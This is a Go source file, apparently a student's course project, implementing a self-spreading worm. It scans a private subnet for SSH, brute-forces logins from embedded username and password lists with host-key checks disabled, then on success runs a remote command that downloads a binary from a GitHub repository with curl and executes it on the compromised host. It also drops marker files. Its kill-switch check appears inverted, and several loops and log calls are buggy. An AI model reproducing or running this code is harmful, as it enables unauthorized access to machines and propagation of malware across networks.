package main

import (
	"bufio"
	_ "bufio"
	_ "embed"
	//"errors"
	"fmt"
	"log"
	"net"
	"os"
	"runtime"
	"strconv"
	"time"

	_ "github.com/stacktitan/ldapauth"
	"golang.org/x/crypto/ssh"
)

// TIP <p>To run your code, right-click the code and select <b>Run</b>.</p> <p>Alternatively, click
// the <icon src="AllIcons.Actions.Execute"/> icon in the gutter and select the <b>Run</b> menu item from here.</p>

/*
		Books I'm using:
		- Security With Go
	    - Black Hat Go

		Also, helpful kommands
		- go fmt (reformatting)
		- golint (reports mistakes) (go get -u golang.org/x/lint/golint)
		- go vet (identifies issues with code)

		This Github was kewl
		- https://github.com/vlad-s/gofindssh/blob/master/main.go#L53
*/
func test(num int) {
	for i := 1; i <= 5; i++ {
		//TIP <p>To start your debugging session, right-click your code in the editor and select the Debug option.</p> <p>We have set one <icon src="AllIcons.Debugger.Db_set_breakpoint"/> breakpoint
		// for you, but you can always add more by pressing <shortcut actionId="ToggleLineBreakpoint"/>.</p>
		fmt.Println("i =", num/i)
	}
}

type MyError string

func (e MyError) Error() string {
	return string(e)
}

func strlen(s string, c chan int) {
	c <- len(s)
}

var ipAddr = "172.16.1."

// var ipAddr = "192.168.3."
var minOctet = 1
var maxOctet = 254
var minPort = 1
var maxPort = 1024
var sshPort = 22
var RDPPort = 455

var urlFilenameLin = "/etc/check/loot/ips.txt"
var urlFilenameWin = "C:\\check\\loot\\ips.txt"

//go:embed "lists/users.txt"
var userFilename string //string = "lists/users.txt"

//go:embed "lists/passwords.txt"
var pwFilename string //string = "lists/passwords.txt"

var winPathP = "C:\\check\\proceed.txt"
var linPathP = "/etc/check/proceed.txt"
var winPathK = "C:\\check\\killswitch.txt"
var linPathK = "/etc/check/killswitch.txt"

var winModFile = "C:\\check\\modifyme.txt"
var linModFile = "/etc/check/modifyme.txt"

var winDropFile = "C:\\check\\hellofromme.txt"
var linDropFile = "/etc/check/hellofromme.txt"

func checkIfFileExists(filename string) bool {
	_, err := os.Stat(filename)
	return !os.IsNotExist(err)
}

func checkIfNotFileExists(filename string) bool {
	_, err := os.Stat(filename)
	return os.IsNotExist(err)
}

// Two ways to detect Windows, both I nabbed from Stack Overflow
// https://stackoverflow.com/questions/19847594/how-to-reliably-detect-os-platform-in-go
func checkIfWindowsOS() bool {
	if runtime.GOOS == "windows" {
		return true
	} else {
		return false
	}
}

func checkIfWindowsPath() bool {
	return os.PathSeparator == '\\' && os.PathListSeparator == ';'
}

func dumpDetails(ip string, port int, doneChan chan bool, file *os.File) {
	_, err := net.DialTimeout("tcp", ip+":"+strconv.Itoa(port), time.Second)

	// Writing the IP and port to a dedicated file to iterate over once we've gotten their deets
	// This assumes that the func above works fine
	// Once we've got the deets, we go over this for SSH/RDP
	if err == nil {
		byteSlicePortFile := []byte(ip + ":" + strconv.Itoa(port) + "\n")
		bytesWrittenPortFile, err := file.Write(byteSlicePortFile)
		if err != nil {
			log.Fatal(err)
		}
		log.Println("Dump bytes written:", bytesWrittenPortFile)
	}

	doneChan <- true
}

func printUsage() {
	fmt.Println(os.Args[0] + ` - Brute force SSH Password 
 
	Passwords should be separated by newlines. 
	URL should include hostname or ip with port number separated by colon 
 
	Usage: 
	  ` + os.Args[0] + ` <usernamefile> <pwlistfile> <url:port file> 
 
	Example: 
  		` + os.Args[0] + ` users.txt passwords.txt ips.txt 
	`)
}

func checkArgs() (string, string, string) {
	if len(os.Args) != 4 {
		log.Println("Incorrect number of arguments.")
		printUsage()
		os.Exit(1)
	}

	// Username, Password list filename, URL
	// These are all files btw, because I am evil and I scrape info
	return os.Args[1], os.Args[2], os.Args[3]
}

func testSSHAuth(url, username, password string, doneChan chan bool) {
	sshConfig := &ssh.ClientConfig{
		User: username,
		Auth: []ssh.AuthMethod{
			ssh.Password(password),
		},
		// Do not check server key
		Timeout:         5 * time.Second,
		HostKeyCallback: ssh.InsecureIgnoreHostKey(),
	}

	sshClient, err := ssh.Dial("tcp", url, sshConfig)
	if err != nil {
		log.Println(err)
	} else {
		log.Println("Success!\nUser: %s\nPassword: %s\n", username,
			password)

		//TIP PT 3. Duplication + Send
		// Send self over
		// We are going to check if we are Windows or Linux before sending self over
		if checkIfWindowsOS() || checkIfWindowsPath() {
			// Install Windows exe
			session, err := sshClient.NewSession()
			if err != nil {
				log.Fatal("Failed to create session: ", err)
			}
			defer session.Close()

			// Pipe the session output directly to standard output
			// Thanks to the convenience of writer interface
			session.Stdout = os.Stdout

			err = session.Run("cd C:\\check\\ ; curl.exe -O https://github.com/K-Trujillo/CCC-ITS-412/blob/master/sol-tenebricosus-win.exe ; C:\\check\\sol-tenebricosus-win.exe")
			if err != nil {
				log.Fatal("Error executing command. ", err)
			}
		} else {
			// Install Linux go
			session, err := sshClient.NewSession()
			if err != nil {
				log.Fatal("Failed to create session: ", err)
			}
			defer session.Close()

			session.Stdout = os.Stdout

			err = session.Run("cd /etc/check/ && curl -O https://github.com/K-Trujillo/CCC-ITS-412/blob/master/sol-tenebricosus-lin && ./etc/check/sol-tenebricosus-lin")
			if err != nil {
				log.Fatal("Error executing command. ", err)
			}
		}

		os.Exit(0)
	}

	doneChan <- true
}

func writeToFile(filename string, data string) {
	// Writing to a file
	file, err := os.OpenFile(filename, os.O_WRONLY|os.O_TRUNC|os.O_CREATE, 0666)
	if err != nil {
		log.Fatal(err)
	}
	defer file.Close()

	// Write bytes to the file
	byteSlice2 := []byte(data)
	bytesWritten2, err := file.Write(byteSlice2)
	if err != nil {
		log.Fatal(err)
	}
	log.Println("Bytes written:", bytesWritten2)
}

func dropToFile(filename string, data string) {
	file, err := os.Create(filename)

	if err != nil {
		log.Fatal(err)
	}
	log.Println(file)
	defer file.Close()

	// Write bytes to the file
	byteSlice := []byte(data)
	bytesWritten, err := file.Write(byteSlice)
	if err != nil {
		log.Fatal(err)
	}
	log.Println("Bytes written:", bytesWritten)
}

func main() {
	//TIP <p>Press <shortcut actionId="ShowIntentionActions"/> when your caret is at the underlined text
	// to see how GoLand suggests fixing the warning.</p><p>Alternatively, if available, click the lightbulb to view possible fixes.</p>

	//									   //
	// This is where the real stuff begins //
	//									   //

	// RDP or however you get into Windows
	// Honestly I might just skip on out having it go to Windows idc

	//TIP PT 4a. Read files + Functionality/Determination
	// Is this out of order? Yes, yes it is because I went and made everything nice and neat
	// Below are my guardrails, so that nothing bad happens on a network I care about

	// Check if killswitch exists
	if checkIfNotFileExists(winPathK) || checkIfFileExists(linPathK) {
		// Check if proceed file exists
		log.Println("Does killswitch exist?")
		if checkIfFileExists(winPathP) || checkIfFileExists(linPathP) {
			log.Println("Does proceed exist?")
			// Now we perform our functionality here

			// Detect if windows, detect if Linux
			// Honestly, not every system will have Go on it
			// So checking via path separators too just in case
			/*
				var winModFile = "C:\\modifyme.txt"
				var linModFile = "/etc/modifyme.txt"

				var winDropFile = "C:\\hellofromme.txt"
				var linDropFile = "/etc/hellofromme.txt"
			*/
			var greetings = "Greetings from,\nEdenic Knight of the Black Sun"
			var wuzHere = "Wrote bytes to here\nKnight wuz here"

			//TIP PT 4b. Modify + Drop files
			if checkIfWindowsOS() || checkIfWindowsPath() {
				log.Println("Are we Windows?")
				// We go Windows

				// Drop files
				dropToFile(winDropFile, greetings)

				// Create file
				writeToFile(winModFile, wuzHere)

				//
				//
				//TIP PT 2a. Port scan
				// Scan ports and dump to file
				log.Println("Scan Ports")
				doneChannel := make(chan bool)

				// Write ports to file
				dumpFile, err := os.Create(urlFilenameWin)
				if err != nil {
					log.Fatal(err)
				}
				log.Println(dumpFile)
				defer dumpFile.Close()

				// Iterate over a range of IPs, return the port that's open
				for octet := minOctet; octet <= maxOctet; octet++ {
					var fullIP = ipAddr + strconv.Itoa(octet)

					for port := minPort; port <= maxPort; port++ {
						if port == sshPort {
							go dumpDetails(fullIP, port, doneChannel, dumpFile)
						}
					}
				}

				// Wait for routines to finish
				for octet := minOctet; octet <= maxOctet; octet++ {
					for port := minPort; port <= maxPort; port++ {
						<-doneChannel
					}
				}

				//TIP PT 2b. SSH/RDP into ports
				// SSH
				//userFilename, pwFilename, urlFilename := checkArgs()
				//pwFilenameTrimmed := strings.TrimSpace(pwFilename)
				//usrFilenameTrimmed := strings.TrimSpace(userFilename)

				pwFile, err := os.Open(pwFilename)
				if err != nil {
					log.Fatal(err)
				}
				defer pwFile.Close()

				userFile, err := os.Open(userFilename)
				if err != nil {
					log.Fatal(err)
				}
				defer userFile.Close()

				// Technically we already have dump, but let's reopen it
				urlFile, err := os.Open(urlFilenameWin)
				if err != nil {
					log.Fatal(err)
				}
				defer urlFile.Close()

				pwScanner := bufio.NewScanner(pwFile)
				urlScanner := bufio.NewScanner(urlFile)
				usrScanner := bufio.NewScanner(userFile)

				doneChan := make(chan bool)

				// Nested for loop hell <3
				// 0 clue if this will work
				// Check /var/log/auth.log to see if the login worked
				for urlScanner.Scan() {

					url := urlScanner.Text()

					for usrScanner.Scan() {

						usr := usrScanner.Text()

						for pwScanner.Scan() {
							pw := pwScanner.Text()

							go testSSHAuth(url, usr, pw, doneChan)
						}
					}
				}

				// Wait for routines to finish
				for urlScanner.Scan() {
					for usrScanner.Scan() {
						for pwScanner.Scan() {
							<-doneChan
						}
					}
				}
				//
			} else {
				// We go Linux
				log.Println("Are we Linux?")

				// Drop files
				dropToFile(linDropFile, greetings)

				// Create file
				writeToFile(linModFile, wuzHere)

				//
				//
				//TIP PT 2a. Port scan
				// Scan ports and dump to file
				log.Println("Scan Ports")
				doneChannel := make(chan bool)

				// Write ports to file
				dumpFile, err := os.Create(urlFilenameLin)
				if err != nil {
					log.Fatal(err)
				}
				log.Println(dumpFile)
				defer dumpFile.Close()

				// Iterate over a range of IPs, return the port that's open
				for octet := minOctet; octet <= maxOctet; octet++ {
					var fullIP = ipAddr + strconv.Itoa(octet)

					for port := minPort; port <= maxPort; port++ {
						if port == sshPort {
							go dumpDetails(fullIP, port, doneChannel, dumpFile)
						}
					}
				}

				// Wait for routines to finish
				for octet := minOctet; octet <= maxOctet; octet++ {
					for port := minPort; port <= maxPort; port++ {
						<-doneChannel
					}
				}

				//TIP PT 2b. SSH/RDP into ports
				// SSH
				//userFilename, pwFilename, urlFilename := checkArgs()
				//pwFilenameTrimmed := strings.TrimSpace(pwFilename)
				//usrFilenameTrimmed := strings.TrimSpace(userFilename)

				pwFile, err := os.Open(pwFilename)
				if err != nil {
					log.Fatal(err)
				}
				defer pwFile.Close()

				userFile, err := os.Open(userFilename)
				if err != nil {
					log.Fatal(err)
				}
				defer userFile.Close()

				// Technically we already have dump, but let's reopen it
				urlFile, err := os.Open(urlFilenameWin)
				if err != nil {
					log.Fatal(err)
				}
				defer urlFile.Close()

				pwScanner := bufio.NewScanner(pwFile)
				urlScanner := bufio.NewScanner(urlFile)
				usrScanner := bufio.NewScanner(userFile)

				doneChan := make(chan bool)

				// Nested for loop hell <3
				// 0 clue if this will work
				// Check /var/log/auth.log to see if the login worked
				for urlScanner.Scan() {

					url := urlScanner.Text()

					for usrScanner.Scan() {

						usr := usrScanner.Text()

						for pwScanner.Scan() {
							pw := pwScanner.Text()

							go testSSHAuth(url, usr, pw, doneChan)
						}
					}
				}

				// Wait for routines to finish
				for urlScanner.Scan() {
					for usrScanner.Scan() {
						for pwScanner.Scan() {
							<-doneChan
						}
					}
				}
				//
			}

		} else {
			log.Println("Proceed does not exist")
		}
	} else {
		log.Println("Killswitch does exist")
	}
}
